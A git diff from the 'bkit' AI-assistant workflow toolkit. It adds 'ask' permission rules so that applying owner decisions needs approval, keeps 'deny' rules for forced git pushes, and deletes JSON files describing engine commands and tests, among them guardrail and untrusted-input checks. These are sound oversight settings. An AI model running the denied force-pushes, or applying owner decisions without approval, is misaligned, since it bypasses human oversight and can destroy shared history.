+      "cd * && pnpm tsx */cli.js decisions apply --by owner": "ask",
+      "cd * && pnpm tsx */cli.js decisions apply --by owner *": "ask",
+      "cd * && pnpm tsx */cli.js decisions apply * --by owner": "ask",
+      "cd * && pnpm tsx */cli.js decisions apply * --by owner *": "ask",
+      "cd * && pnpm exec tsx */cli.js decisions apply --by=owner": "ask",
+      "cd * && pnpm exec tsx */cli.js decisions apply --by=owner *": "ask",
+      "cd * && pnpm exec tsx */cli.js decisions apply * --by=owner": "ask",
+      "cd * && pnpm exec tsx */cli.js decisions apply * --by=owner *": "ask",
+      "cd * && pnpm exec tsx */cli.js decisions apply --by owner": "ask",
+      "cd * && pnpm exec tsx */cli.js decisions apply --by owner *": "ask",
+      "cd * && pnpm exec tsx */cli.js decisions apply * --by owner": "ask",
+      "cd * && pnpm exec tsx */cli.js decisions apply * --by owner *": "ask",
+      "cd * && node */cli.ts decisions apply --by=owner": "ask",
+      "cd * && node */cli.ts decisions apply --by=owner *": "ask",
+      "cd * && node */cli.ts decisions apply * --by=owner": "ask",
+      "cd * && node */cli.ts decisions apply * --by=owner *": "ask",
+      "cd * && node */cli.ts decisions apply --by owner": "ask",
+      "cd * && node */cli.ts decisions apply --by owner *": "ask",
+      "cd * && node */cli.ts decisions apply * --by owner": "ask",
+      "cd * && node */cli.ts decisions apply * --by owner *": "ask",
+      "cd * && tsx */cli.ts decisions apply --by=owner": "ask",
+      "cd * && tsx */cli.ts decisions apply --by=owner *": "ask",
+      "cd * && tsx */cli.ts decisions apply * --by=owner": "ask",
+      "cd * && tsx */cli.ts decisions apply * --by=owner *": "ask",
+      "cd * && tsx */cli.ts decisions apply --by owner": "ask",
+      "cd * && tsx */cli.ts decisions apply --by owner *": "ask",
+      "cd * && tsx */cli.ts decisions apply * --by owner": "ask",
+      "cd * && tsx */cli.ts decisions apply * --by owner *": "ask",
+      "cd * && pnpm tsx */cli.ts decisions apply --by=owner": "ask",
+      "cd * && pnpm tsx */cli.ts decisions apply --by=owner *": "ask",
+      "cd * && pnpm tsx */cli.ts decisions apply * --by=owner": "ask",
+      "cd * && pnpm tsx */cli.ts decisions apply * --by=owner *": "ask",
+      "cd * && pnpm tsx */cli.ts decisions apply --by owner": "ask",
+      "cd * && pnpm tsx */cli.ts decisions apply --by owner *": "ask",
+      "cd * && pnpm tsx */cli.ts decisions apply * --by owner": "ask",
+      "cd * && pnpm tsx */cli.ts decisions apply * --by owner *": "ask",
+      "cd * && pnpm exec tsx */cli.ts decisions apply --by=owner": "ask",
+      "cd * && pnpm exec tsx */cli.ts decisions apply --by=owner *": "ask",
+      "cd * && pnpm exec tsx */cli.ts decisions apply * --by=owner": "ask",
+      "cd * && pnpm exec tsx */cli.ts decisions apply * --by=owner *": "ask",
+      "cd * && pnpm exec tsx */cli.ts decisions apply --by owner": "ask",
+      "cd * && pnpm exec tsx */cli.ts decisions apply --by owner *": "ask",
+      "cd * && pnpm exec tsx */cli.ts decisions apply * --by owner": "ask",
+      "cd * && pnpm exec tsx */cli.ts decisions apply * --by owner *": "ask",
       "git push --force*": "deny",
       "git push *--force*": "deny",
       "git push --force-with-lease*": "deny",

### floorplan/descriptions/engine.commands--1.json
diff --git a/floorplan/descriptions/engine.commands--1.json b/floorplan/descriptions/engine.commands--1.json
deleted file mode 100644
index 5f2b8b9bd..000000000
--- a/floorplan/descriptions/engine.commands--1.json
+++ /dev/null
@@ -1,164 +0,0 @@
-{
-  "files": {
-    ".bkit/core/engine/commands/analysis.ts": {
-      "name": "Workflow measurement calculations",
-      "description": "Calculates rates, elapsed time and relationships used in workflow reports."
-    },
-    ".bkit/core/engine/commands/ci/ci.ts": {
-      "name": "Quality gate commands",
-      "description": "Runs the quality checks shared by automated builds and local Git hooks."
-    },
-    ".bkit/core/engine/commands/ci/pins.ts": {
-      "name": "Verified tool downloads",
-      "description": "Downloads pinned checking tools and verifies their expected content hashes."
-    },
-    ".bkit/core/engine/commands/ci/push-gate.ts": {
-      "name": "Completed check receipts",
-      "description": "Records successful checks against committed content so linked worktrees can reuse valid evidence."
-    },
-    ".bkit/core/engine/commands/comply.ts": {
-      "name": "Workflow compliance grading",
-      "description": "Checks recorded work against workflow rules and records compliance results."
-    },
-    ".bkit/core/engine/commands/land.ts": {
-      "name": "Shared branch landing",
-      "description": "Builds commits in a temporary checkout based on the current development branch and pushes the result there."
-    },
-    ".bkit/core/engine/commands/launch.ts": {
-      "name": "Assistant application launch",
-      "description": "Starts Cursor or OpenCode with the project's bkit environment settings."
-    },
-    ".bkit/core/engine/commands/lib.ts": {
-      "name": "Shared command execution",
-      "description": "Provides common command arguments, process execution, output and activity recording."
-    },
-    ".bkit/core/engine/commands/registry.ts": {
-      "name": "Available workflow commands",
-      "description": "Registers the command groups and operations exposed by the workflow engine."
-    },
-    ".bkit/core/engine/commands/setup/setup.ts": {
-      "name": "Release branch protection",
-      "description": "Applies bkit's protection policy to the main release branch."
-    },
-    ".bkit/core/engine/commands/stats.ts": {
-      "name": "Repository workflow report",
-      "description": "Produces the repository's workflow measurement report from local records."
-    },
-    ".bkit/core/engine/commands/telemetry.ts": {
-      "name": "Workflow measurement summary",
-      "description": "Prints the measurement summary used when a workflow closes."
-    },
-    ".bkit/core/engine/commands/tips.ts": {
-      "name": "Setup advice command",
-      "description": "Prints setup recommendations for the project or selected workflow."
-    },
-    ".bkit/core/engine/commands/workflow/branches.ts": {
-      "name": "Feature branch operations",
-      "description": "Updates, pushes and lands feature branches while recording required branch evidence."
-    },
-    ".bkit/core/engine/commands/workflow/challenge.ts": {
-      "name": "Review finding merge",
-      "description": "Combines build-review findings into the implementation plan."
-    },
-    ".bkit/core/engine/commands/workflow/completeness.ts": {
-      "name": "Workflow completeness check",
-      "description": "Checks that a run recorded every required step and command."
-    },
-    ".bkit/core/engine/commands/workflow/context.ts": {
-      "name": "Workflow evidence preparation",
-      "description": "Fetches project evidence, prepares diffs and task briefs, and limits oversized context files."
-    },
-    ".bkit/core/engine/commands/workflow/counters.ts": {
-      "name": "Attempt limits",
-      "description": "Derives attempt counts from progress records and applies retry allowances."
-    },
-    ".bkit/core/engine/commands/workflow/decisions.ts": {
-      "name": "Owner decision records",
-      "description": "Prepares owner questions, applies answers and tracks decisions awaiting action."
-    },
-    ".bkit/core/engine/commands/workflow/disk.ts": {
-      "name": "Project cleanup command",
-      "description": "Runs the person's configured disk-cleanup steps."
-    },
-    ".bkit/core/engine/commands/workflow/fids.ts": {
-      "name": "Feature identity resolution",
-      "description": "Resolves features and plans from issue references, branch names and workflow markers."
-    },
-    ".bkit/core/engine/commands/workflow/issues.ts": {
-      "name": "Issue tracker operations",
-      "description": "Prepares and sends issue text, labels and comments through the selected tracker."
-    },
-    ".bkit/core/engine/commands/workflow/ledgers.ts": {
-      "name": "Workflow record operations",
-      "description": "Validates, appends, combines and commits bookkeeping records using explicitly allowed paths."
-    },
-    ".bkit/core/engine/commands/workflow/locks.ts": {
-      "name": "Feature workflow locks",
-      "description": "Prevents competing workflows from owning the same feature at once."
-    },
-    ".bkit/core/engine/commands/workflow/plan-blocks.ts": {
-      "name": "Implementation task reader",
-      "description": "Reads structured task groups and required fields from plans and change requests."
-    },
-    ".bkit/core/engine/commands/workflow/plan-versions.ts": {
-      "name": "Latest plan draft",
-      "description": "Selects the newest numbered plan draft in a run's log folder."
-    },
-    ".bkit/core/engine/commands/workflow/plans.ts": {
-      "name": "Design handoff comments",
-      "description": "Reads suggested workstreams and plans from a design and prepares its issue handoff."
-    },
-    ".bkit/core/engine/commands/workflow/prs.ts": {
-      "name": "Pull request operations",
-      "description": "Opens, inspects, updates and merges pull requests while recording closing evidence."
-    },
-    ".bkit/core/engine/commands/workflow/repo.ts": {
-      "name": "Repository workflow facts",
-      "description": "Collects repository facts and checks workflow dispatch prerequisites."
-    },
-    ".bkit/core/engine/commands/workflow/roadmap.ts": {
-      "name": "Feature roadmap updates",
-      "description": "Builds the roadmap from feature records and copies closing updates to the development branch."
-    },
-    ".bkit/core/engine/commands/workflow/run-facts.ts": {
-      "name": "Measured workflow outcomes",
-      "description": "Derives change, step, test and plan measurements from actual run evidence."
-    },
-    ".bkit/core/engine/commands/workflow/runs.ts": {
-      "name": "Remote test evidence",
-      "description": "Waits for and validates GitHub Actions runs and prepares evidence for automatically routed workflows."
-    },
-    ".bkit/core/engine/commands/workflow/runtime.ts": {
-      "name": "Execution environment checks",
-      "description": "Identifies the execution environment and checks which workflow actions it permits."
-    },
-    ".bkit/core/engine/commands/workflow/skills.ts": {
-      "name": "Temporary skill removal",
-      "description": "Removes third-party skills that the permanent registry does not retain."
-    },
-    ".bkit/core/engine/commands/workflow/status.ts": {
-      "name": "Workflow progress operations",
-      "description": "Reads and annotates progress, routing and resumption information."
-    },
-    ".bkit/core/engine/commands/workflow/step-table.ts": {
-      "name": "Workflow step order",
-      "description": "Defines workflow steps and determines where interrupted work resumes."
-    },
-    ".bkit/core/engine/commands/workflow/steps.ts": {
-      "name": "Step completion checks",
-      "description": "Records step results, reads reviewer verdicts and checks required evidence."
-    },
-    ".bkit/core/engine/commands/workflow/summary-findings.ts": {
-      "name": "Review resolution evidence",
-      "description": "Checks whether later execution and verification resolve recorded review findings."
-    },
-    ".bkit/core/engine/commands/workflow/summary.ts": {
-      "name": "Workflow closing summary",
-      "description": "Builds a verdict, reasons and next-command recommendation from recorded evidence."
-    },
-    ".bkit/core/engine/commands/workflow/tasks.ts": {
-      "name": "Plan task progress",
-      "description": "Reads and updates task completion boxes in implementation plans."
-    }
-  }
-}

### floorplan/descriptions/tests.audit--1.json
diff --git a/floorplan/descriptions/tests.audit--1.json b/floorplan/descriptions/tests.audit--1.json
deleted file mode 100644
index 1711b78e0..000000000
--- a/floorplan/descriptions/tests.audit--1.json
+++ /dev/null
@@ -1,164 +0,0 @@
-{
-  "files": {
-    ".bkit/core/engine/audits/hooks/antigravity-hook-commands.integration.test.ts": {
-      "name": "Antigravity command checks",
-      "description": "Checks that installed Antigravity hooks run from both supported starting directories."
-    },
-    ".bkit/core/engine/audits/hooks/gateguard-claude.integration.test.ts": {
-      "name": "Claude editing advice checks",
-      "description": "Checks that Claude receives the required advice before editing protected project files."
-    },
-    ".bkit/core/engine/audits/hooks/gateguard-cursor.integration.test.ts": {
-      "name": "Cursor editing advice checks",
-      "description": "Runs Cursor's editing adviser and checks that its shared rules match the other assistants."
-    },
-    ".bkit/core/engine/audits/hooks/gateguard-dogfood.integration.test.ts": {
-      "name": "Repository authoring advice checks",
-      "description": "Checks the editing reminders specific to maintaining bkit's own sources."
-    },
-    ".bkit/core/engine/audits/hooks/gateguard-opencode.test.ts": {
-      "name": "OpenCode editing advice checks",
-      "description": "Checks that OpenCode receives the required advice before project edits."
-    },
-    ".bkit/core/engine/audits/hooks/gateguard-parity.integration.test.ts": {
-      "name": "Cross-assistant editing checks",
-      "description": "Applies the same editing-advice cases to every supported assistant."
-    },
-    ".bkit/core/engine/audits/hooks/guardrails-antigravity.integration.test.ts": {
-      "name": "Antigravity safety checks",
-      "description": "Checks Antigravity's handling of destructive commands and attempts to read secret files."
-    },
-    ".bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts": {
-      "name": "Cursor safety checks",
-      "description": "Checks that Cursor's command and secret protections agree with the other assistants."
-    },
-    ".bkit/core/engine/audits/hooks/preflight-sh.integration.test.ts": {
-      "name": "Session-start checks",
-      "description": "Runs session-start scripts and checks their handling of project prerequisites."
-    },
-    ".bkit/core/engine/audits/hooks/readguard-parity.integration.test.ts": {
-      "name": "Cross-assistant reading checks",
-      "description": "Applies the same file-reading advice cases to every supported assistant."
-    },
-    ".bkit/core/engine/audits/hooks/session-rules-advisory.integration.test.ts": {
-      "name": "First-action reminder checks",
-      "description": "Checks that assistants without a session-start event receive one rules reminder on their first action."
-    },
-    ".bkit/core/engine/audits/repo/bats-setup-suite.integration.test.ts": {
-      "name": "Shell test isolation checks",
-      "description": "Checks that shell tests run away from the repository they must not modify."
-    },
-    ".bkit/core/engine/audits/repo/config-keys.test.ts": {
-      "name": "Project settings checks",
-      "description": "Checks the bkit settings declared by this repository's package manifest."
-    },
-    ".bkit/core/engine/audits/repo/dogfood-noop.test.ts": {
-      "name": "Installed copy equality checks",
-      "description": "Checks that this repository's installed copies match the rendered source templates."
-    },
-    ".bkit/core/engine/audits/repo/dogfood-templates.test.ts": {
-      "name": "Adopted template checks",
-      "description": "Checks that bkit uses its own project templates according to the consumer installation contract."
-    },
-    ".bkit/core/engine/audits/repo/json-parse-owner.test.ts": {
-      "name": "JSON error ownership checks",
-      "description": "Checks that failed JSON parsing is handled in the single shared owner."
-    },
-    ".bkit/core/engine/audits/repo/ledger-integrity.test.ts": {
-      "name": "Live record integrity checks",
-      "description": "Checks that the repository's recorded decisions and workflow evidence remain machine-readable."
-    },
-    ".bkit/core/engine/audits/repo/ledger-read-idiom.test.ts": {
-      "name": "Documented record reader checks",
-      "description": "Runs the documented record reader and checks that it selects current entries without changing files."
-    },
-    ".bkit/core/engine/audits/repo/package-json.test.ts": {
-      "name": "Package manifest checks",
-      "description": "Checks the package's required distribution settings and metadata."
-    },
-    ".bkit/core/engine/audits/repo/readme-models.test.ts": {
-      "name": "Published model table checks",
-      "description": "Checks that the product guide's model table agrees with the installed model choices and scores."
-    },
-    ".bkit/core/engine/audits/repo/release-workflow.integration.test.ts": {
-      "name": "Release archive checks",
-      "description": "Builds real package archives and checks the files included for distribution."
-    },
-    ".bkit/core/engine/audits/repo/release-workflow.test.ts": {
-      "name": "Release workflow structure checks",
-      "description": "Checks the required structure of the package publishing workflow."
-    },
-    ".bkit/core/engine/audits/repo/rules-sync.test.ts": {
-      "name": "Shared rule equality checks",
-      "description": "Checks that managed rule blocks stay identical to their source."
-    },
-    ".bkit/core/engine/audits/repo/shipped-docs-refs.test.ts": {
-      "name": "Public documentation checks",
-      "description": "Checks that shipped documentation contains no private internal identifiers."
-    },
-    ".bkit/core/engine/audits/repo/test-file-script.integration.test.ts": {
-      "name": "Single-file runner checks",
-      "description": "Checks that the repository's test and lint commands accept every supported test file kind."
-    },
-    ".bkit/core/engine/audits/repo/version-hashes.test.ts": {
-      "name": "Managed fingerprint checks",
-      "description": "Checks that installation fingerprints record only files owned by bkit."
-    },
-    ".bkit/core/engine/audits/repo/vitest-repo-config-guard.test.ts": {
-      "name": "Repository protection checks",
-      "description": "Checks that tests cannot silently change the repository's Git identity or layout."
-    },
-    ".bkit/core/engine/audits/repo/vitest-test-lock.integration.test.ts": {
-      "name": "Test lock execution checks",
-      "description": "Checks test-run coordination using the real shared machine lock."
-    },
-    ".bkit/core/engine/audits/repo/vitest-test-lock.test.ts": {
-      "name": "Test lock decision checks",
-      "description": "Checks when a test run needs the shared machine lock and how it uses its worker budget."
-    },
-    ".bkit/core/engine/audits/repo/vitest-timeout-budget.test.ts": {
-      "name": "Test time allowance checks",
-      "description": "Checks that test time limits scale with machine load and remain capped and connected to each runner."
-    },
-    ".bkit/core/engine/audits/templates/auto-route-marker.integration.test.ts": {
-      "name": "Automatic routing marker checks",
-      "description": "Checks the commit marker that allows eligible post-merge runs through the cloud workflow gate."
-    },
-    ".bkit/core/engine/audits/templates/branding.test.ts": {
-      "name": "Consumer naming checks",
-      "description": "Checks that commands and files presented to consumer projects carry the required bkit naming."
-    },
-    ".bkit/core/engine/audits/templates/ci-scripts.test.ts": {
-      "name": "Automation helper checks",
-      "description": "Checks the helper scripts shipped for project automation."
-    },
-    ".bkit/core/engine/audits/templates/cloud-ctx-step.integration.test.ts": {
-      "name": "Cloud startup context checks",
-      "description": "Checks cloud workflow credential gates and feature context selection."
-    },
-    ".bkit/core/engine/audits/templates/context-fetch-contexts.test.ts": {
-      "name": "Context menu equality checks",
-      "description": "Checks that documented evidence sources match the sources accepted by the runner."
-    },
-    ".bkit/core/engine/audits/templates/context-github-ci-block.test.ts": {
-      "name": "GitHub evidence checks",
-      "description": "Checks the documented block for collecting GitHub automated-check evidence."
-    },
-    ".bkit/core/engine/audits/templates/context-templates.test.ts": {
-      "name": "Provider evidence template checks",
-      "description": "Checks the provider-specific templates used to collect external evidence."
-    },
-    ".bkit/core/engine/audits/templates/context-vercel-block.test.ts": {
-      "name": "Vercel evidence checks",
-      "description": "Checks the documented block for collecting Vercel evidence."
-    },
-    ".bkit/core/engine/audits/templates/disk-prune-worktrees.integration.test.ts": {
-      "name": "Checkout cleanup execution checks",
-      "description": "Runs the example cleanup step against temporary repositories and extra checkouts."
-    },
-    ".bkit/core/engine/audits/templates/disk-prune.test.ts": {
-      "name": "Disk cleanup template checks",
-      "description": "Checks shipped disk-cleanup examples and the commands that start them."
-    }
-  }
-}

### floorplan/descriptions/tests.audit--2.json
diff --git a/floorplan/descriptions/tests.audit--2.json b/floorplan/descriptions/tests.audit--2.json
deleted file mode 100644
index 409cefa93..000000000
--- a/floorplan/descriptions/tests.audit--2.json
+++ /dev/null
@@ -1,164 +0,0 @@
-{
-  "files": {
-    ".bkit/core/engine/audits/templates/husky-pre-push.integration.test.ts": {
-      "name": "Before-push execution checks",
-      "description": "Runs the shipped before-push script and checks its required gates."
-    },
-    ".bkit/core/engine/audits/templates/insert-ignore.test.ts": {
-      "name": "Table formatting helper checks",
-      "description": "Checks that the table helper preserves formatting without adding duplicate ignore markers."
-    },
-    ".bkit/core/engine/audits/templates/machine-lock.integration.test.ts": {
-      "name": "Machine lock behavior checks",
-      "description": "Runs the shared machine lock with real processes to check exclusive access and cleanup."
-    },
-    ".bkit/core/engine/audits/templates/mcp-toolsets.test.ts": {
-      "name": "GitHub tool access checks",
-      "description": "Checks that GitHub assistant connections include the tools needed for automated-check evidence."
-    },
-    ".bkit/core/engine/audits/templates/secrets-sync.integration.test.ts": {
-      "name": "Secret synchronization checks",
-      "description": "Checks the shipped tool for comparing and updating remote secret settings."
-    },
-    ".bkit/core/engine/audits/templates/settings-ask-rules.test.ts": {
-      "name": "Command approval settings checks",
-      "description": "Checks that shipped Claude settings avoid content-specific download approval rules."
-    },
-    ".bkit/core/engine/audits/templates/slop-type-suppression.integration.test.ts": {
-      "name": "Type-check bypass detection checks",
-      "description": "Runs the code-quality scanner to check detection of type-check bypasses and scoped exceptions."
-    },
-    ".bkit/core/engine/audits/templates/telemetry-gitattributes.integration.test.ts": {
-      "name": "Measurement merge settings checks",
-      "description": "Uses Git's attribute resolver to check the merge handling of measurement records."
-    },
-    ".bkit/core/engine/audits/templates/template-action-pins.test.ts": {
-      "name": "Automation version pin checks",
-      "description": "Checks that shipped automation templates pin external actions to specific revisions."
-    },
-    ".bkit/core/engine/audits/templates/template-ci-yml.test.ts": {
-      "name": "Project check workflow checks",
-      "description": "Checks that the filled project workflow is valid and its final status can be found by shipping commands."
-    },
-    ".bkit/core/engine/audits/templates/template-no-userpath.test.ts": {
-      "name": "Portable template path checks",
-      "description": "Checks that plan templates contain no developer-machine absolute paths."
-    },
-    ".bkit/core/engine/audits/templates/template-path-refs.test.ts": {
-      "name": "Template reference boundary checks",
-      "description": "Checks that workflows and prompts do not depend directly on copy-and-own template paths."
-    },
-    ".bkit/core/engine/audits/templates/template-shape.test.ts": {
-      "name": "Document template shape checks",
-      "description": "Checks that plan and audit templates define the required document structure."
-    },
-    ".bkit/core/engine/audits/templates/templates-content.test.ts": {
-      "name": "Seeded template content checks",
-      "description": "Checks the rendered contents of files seeded into consumer projects."
-    },
-    ".bkit/core/engine/audits/templates/templates.test.ts": {
-      "name": "Template ownership checks",
-      "description": "Checks managed markers and content requirements across shipped templates."
-    },
-    ".bkit/core/engine/audits/templates/tmp-prune.test.ts": {
-      "name": "Temporary file cleanup checks",
-      "description": "Checks the shipped temporary-directory cleanup script before projects adopt it."
-    },
-    ".bkit/core/engine/audits/templates/workflow-templates.integration.test.ts": {
-      "name": "Cloud and check workflow tests",
-      "description": "Checks the shipped cloud and project automation workflow templates."
-    },
-    ".bkit/core/engine/audits/workflows/auto-fid-guard.test.ts": {
-      "name": "Feature identifier safety checks",
-      "description": "Checks that automatic routing validates feature identifiers and rejects injected commands or paths."
-    },
-    ".bkit/core/engine/audits/workflows/block-locality-audit.test.ts": {
-      "name": "Self-contained shell block checks",
-      "description": "Checks that each documented shell block defines the variables it uses."
-    },
-    ".bkit/core/engine/audits/workflows/catalog-parity.test.ts": {
-      "name": "Workflow catalog equality checks",
-      "description": "Checks that workflow and agent catalogs agree with their source files."
-    },
-    ".bkit/core/engine/audits/workflows/ci-dispatch-gate-alignment.test.ts": {
-      "name": "Remote check gate alignment",
-      "description": "Checks that workflows use the required remote-check dispatch and shipping revalidation gates."
-    },
-    ".bkit/core/engine/audits/workflows/close-squash.integration.test.ts": {
-      "name": "Workflow closing execution checks",
-      "description": "Runs design and plan closing steps against a real temporary repository and remote."
-    },
-    ".bkit/core/engine/audits/workflows/comply-gate-wiring.test.ts": {
-      "name": "Closing compliance checks",
-      "description": "Checks that workflow closing gates invoke the required compliance checks."
-    },
-    ".bkit/core/engine/audits/workflows/counter-prose-audit.test.ts": {
-      "name": "Attempt counter instruction checks",
-      "description": "Checks that workflow instructions derive attempt counts through the supported record commands."
-    },
-    ".bkit/core/engine/audits/workflows/debug-ci-evidence.integration.test.ts": {
-      "name": "Debug evidence execution checks",
-      "description": "Runs debug evidence collection with the built command-line tool, Git history and project checks."
-    },
-    ".bkit/core/engine/audits/workflows/generated-marker.test.ts": {
-      "name": "Generated comment boundary checks",
-      "description": "Checks the markers that separate generated tracker comments from later workflow inputs."
-    },
-    ".bkit/core/engine/audits/workflows/local-gate-audit.test.ts": {
-      "name": "Project gate instruction checks",
-      "description": "Checks that instructions call declared project gate scripts instead of duplicating their commands."
-    },
-    ".bkit/core/engine/audits/workflows/model-presets-parity.test.ts": {
-      "name": "Model preset documentation checks",
-      "description": "Checks that repeated model summaries agree with the model table read by the installer."
-    },
-    ".bkit/core/engine/audits/workflows/models-table-parity.test.ts": {
-      "name": "Agent model table checks",
-      "description": "Checks that the model table agrees with the agent prompt declarations."
-    },
-    ".bkit/core/engine/audits/workflows/owner-wait-rows.test.ts": {
-      "name": "Owner waiting record checks",
-      "description": "Checks that workflow pauses for the owner write the required waiting records."
-    },
-    ".bkit/core/engine/audits/workflows/prompt-notation.test.ts": {
-      "name": "Prompt notation checks",
-      "description": "Checks the notation used in shipped agent instructions."
-    },
-    ".bkit/core/engine/audits/workflows/question-option-format.test.ts": {
-      "name": "Owner question layout checks",
-      "description": "Checks that questions present their answer options in one consistent format."
-    },
-    ".bkit/core/engine/audits/workflows/runtime-prose-audit.test.ts": {
-      "name": "Runtime instruction presence checks",
-      "description": "Checks that workflow text includes the required runtime capability guidance."
-    },
-    ".bkit/core/engine/audits/workflows/ship-invariants.test.ts": {
-      "name": "Shipping contract checks",
-      "description": "Checks shipping instructions for the required push, staging and step-record contracts."
-    },
-    ".bkit/core/engine/audits/workflows/ship-verdict.integration.test.ts": {
-      "name": "Shipping outcome execution checks",
-      "description": "Runs shipping outcome handling with real shell commands and the built roadmap reader."
-    },
-    ".bkit/core/engine/audits/workflows/skip-ci-subject-audit.test.ts": {
-      "name": "Commit check marker checks",
-      "description": "Checks that instructions apply automated-check suppression markers only in the required commit form."
-    },
-    ".bkit/core/engine/audits/workflows/slash-arg-expansion.test.ts": {
-      "name": "Command argument substitution checks",
-      "description": "Checks that rendered assistant commands preserve safe argument substitution."
-    },
-    ".bkit/core/engine/audits/workflows/telemetry-workflow-writers.test.ts": {
-      "name": "Workflow measurement wiring checks",
-      "description": "Checks that workflow instructions call the required measurement writers."
-    },
-    ".bkit/core/engine/audits/workflows/text-omit-audit.test.ts": {
-      "name": "Command output contract checks",
-      "description": "Checks that workflows do not read fields omitted from a command's default text output."
-    },
-    ".bkit/core/engine/audits/workflows/untrusted-fence.test.ts": {
-      "name": "External evidence boundary checks",
-      "description": "Checks that fetched external text carries one complete untrusted-input boundary."
-    }
-  }
-}

### floorplan/descriptions/tests.engine--1.json
diff --git a/floorplan/descriptions/tests.engine--1.json b/floorplan/descriptions/tests.engine--1.json
deleted file mode 100644
index 373a42e7c..000000000
--- a/floorplan/descriptions/tests.engine--1.json
+++ /dev/null
@@ -1,164 +0,0 @@
-{
-  "files": {
-    ".bkit/core/engine/checks/after/auth.test.ts": {
-      "name": "Service sign-in tests",
-      "description": "Checks that setup warnings detect missing credentials for connected services."
-    },
-    ".bkit/core/engine/checks/after/ci-yml.test.ts": {
-      "name": "Build workflow checks tests",
-      "description": "Checks that installed build workflows declare required checks and inputs."
-    },
-    ".bkit/core/engine/checks/after/github.test.ts": {
-      "name": "GitHub setup tests",
-      "description": "Checks repository protections and issue-tracker setup warnings."
-    },
-    ".bkit/core/engine/checks/after/index.test.ts": {
-      "name": "Installation checklist tests",
-      "description": "Checks how post-install findings become the checklist and saved advisories."
-    },
-    ".bkit/core/engine/checks/after/managed.integration.test.ts": {
-      "name": "Protected branch detection tests",
-      "description": "Checks branch protection detection against a real Git repository."
-    },
-    ".bkit/core/engine/checks/after/managed.test.ts": {
-      "name": "Managed file freshness tests",
-      "description": "Checks that outdated managed files are reported with the right severity."
-    },
-    ".bkit/core/engine/checks/after/suppression.test.ts": {
-      "name": "Advisory opt-out tests",
-      "description": "Checks that project settings select which setup advisories are ignored."
-    },
-    ".bkit/core/engine/checks/after/tools.test.ts": {
-      "name": "Local tooling checks tests",
-      "description": "Checks warnings for missing local tools and mismatched tool setup."
-    },
-    ".bkit/core/engine/checks/before/context-fetch.test.ts": {
-      "name": "Evidence source setup tests",
-      "description": "Checks that projects declare the external evidence sources their workflows need."
-    },
-    ".bkit/core/engine/checks/before/env.test.ts": {
-      "name": "Local environment checks tests",
-      "description": "Checks warnings for missing environment files and tracker-specific credentials."
-    },
-    ".bkit/core/engine/checks/before/files.integration.test.ts": {
-      "name": "Installed file drift tests",
-      "description": "Checks that changed managed text and settings are detected in real installation output."
-    },
-    ".bkit/core/engine/checks/before/files.test.ts": {
-      "name": "Shared file checks tests",
-      "description": "Checks managed blocks and shared-file conditions before installation."
-    },
-    ".bkit/core/engine/checks/before/index.integration.test.ts": {
-      "name": "Tracker selection checks tests",
-      "description": "Checks that setup warnings use the tracker being installed rather than the previous selection."
-    },
-    ".bkit/core/engine/checks/before/index.test.ts": {
-      "name": "Pre-install checklist tests",
-      "description": "Checks repository blockers and combines setup findings before files are written."
-    },
-    ".bkit/core/engine/checks/before/mcp.test.ts": {
-      "name": "Assistant connection checks tests",
-      "description": "Checks that assistant service connections match the project's selected tracker."
-    },
-    ".bkit/core/engine/checks/before/repo.test.ts": {
-      "name": "Repository prerequisite tests",
-      "description": "Checks that installation detects missing or malformed project prerequisites."
-    },
-    ".bkit/core/engine/checks/before/version.test.ts": {
-      "name": "Version downgrade checks tests",
-      "description": "Checks that installation warns before replacing a newer major version with an older one."
-    },
-    ".bkit/core/engine/checks/status-holes.test.ts": {
-      "name": "Workflow evidence gap tests",
-      "description": "Checks that workflow steps and required command calls can be compared with recorded progress."
-    },
-    ".bkit/core/engine/checks/tips/catalogue.test.ts": {
-      "name": "Setup advice catalogue tests",
-      "description": "Checks that setup tips contain complete guidance for each workflow context."
-    },
-    ".bkit/core/engine/checks/tips/detect.test.ts": {
-      "name": "Setup advice detection tests",
-      "description": "Checks how assistant connections and repository conditions select relevant setup tips."
-    },
-    ".bkit/core/engine/checks/tips/index.test.ts": {
-      "name": "Setup advice output tests",
-      "description": "Checks that advice uses the correct checkout and displays the applicable findings."
-    },
-    ".bkit/core/engine/cli.test.ts": {
-      "name": "Command-line selection tests",
-      "description": "Checks command names, module flags and routing into the requested operation."
-    },
-    ".bkit/core/engine/commands/analysis.test.ts": {
-      "name": "Workflow analysis tests",
-      "description": "Checks failure deltas, outcome comparisons and compliance measurements from run records."
-    },
-    ".bkit/core/engine/commands/ci/ci.test.ts": {
-      "name": "Quality command tests",
-      "description": "Checks quality-check decisions and reporting, including newly introduced findings."
-    },
-    ".bkit/core/engine/commands/ci/pins.test.ts": {
-      "name": "Tool version pin tests",
-      "description": "Checks that download versions and matching integrity hashes are read correctly."
-    },
-    ".bkit/core/engine/commands/ci/push-gate.test.ts": {
-      "name": "Push verification tests",
-      "description": "Checks that incremental push checks accept only current, valid proof from earlier successful checks."
-    },
-    ".bkit/core/engine/commands/comply.integration.test.ts": {
-      "name": "Compliance boundary tests",
-      "description": "Checks that real Git changes identify edits to generated assistant copies."
-    },
-    ".bkit/core/engine/commands/comply.test.ts": {
-      "name": "Compliance grading tests",
-      "description": "Checks rules for generated-file edits and commit markers against recorded changes."
-    },
-    ".bkit/core/engine/commands/conventions.test.ts": {
-      "name": "Command convention tests",
-      "description": "Checks that registered commands expose consistent names, options and exit outcomes."
-    },
-    ".bkit/core/engine/commands/install/check.integration.test.ts": {
-      "name": "Installation drift command tests",
-      "description": "Checks that the installed setup detects weakened assistant settings and modified managed files."
-    },
-    ".bkit/core/engine/commands/install/check.test.ts": {
-      "name": "Installed module lookup tests",
-      "description": "Checks which assistant modules are inferred from their installed files."
-    },
-    ".bkit/core/engine/commands/install/doctor.integration.test.ts": {
-      "name": "Doctor command tests",
-      "description": "Checks that the diagnostic command reports installation health in a real project."
-    },
-    ".bkit/core/engine/commands/install/doctor.test.ts": {
-      "name": "Assistant status tests",
-      "description": "Checks read-only reporting of installed assistants, model settings and malformed configuration."
-    },
-    ".bkit/core/engine/commands/install/install.integration.test.ts": {
-      "name": "Installation flow tests",
-      "description": "Checks prerequisites, writes, advisories and preview parity across the complete installation flow."
-    },
-    ".bkit/core/engine/commands/install/install.test.ts": {
-      "name": "Installation helper tests",
-      "description": "Checks staging cleanup, recovery flags and installation message conventions."
-    },
-    ".bkit/core/engine/commands/install/uninstall.integration.test.ts": {
-      "name": "Uninstall preservation tests",
